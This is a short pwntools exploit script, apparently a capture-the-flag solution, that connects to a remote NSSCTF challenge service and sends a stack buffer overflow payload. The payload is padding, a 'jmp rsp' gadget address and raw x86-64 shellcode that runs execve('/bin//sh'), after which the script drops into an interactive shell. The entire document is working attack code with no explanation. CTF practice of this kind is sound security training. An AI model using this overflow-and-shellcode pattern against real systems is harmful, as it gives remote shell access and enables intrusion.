from pwn import *
context(log_level='debug')
p=remote("node4.anna.nssctf.cn",26384)
jmp_rsp=0x4aad46
padding=0x80+8
shc=b'\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x52\x57\x54\x5e\xb0\x3b\x0f\x05'
payload=padding*b'a'+p64(jmp_rsp)+shc
p.sendline(payload)
p.interactive()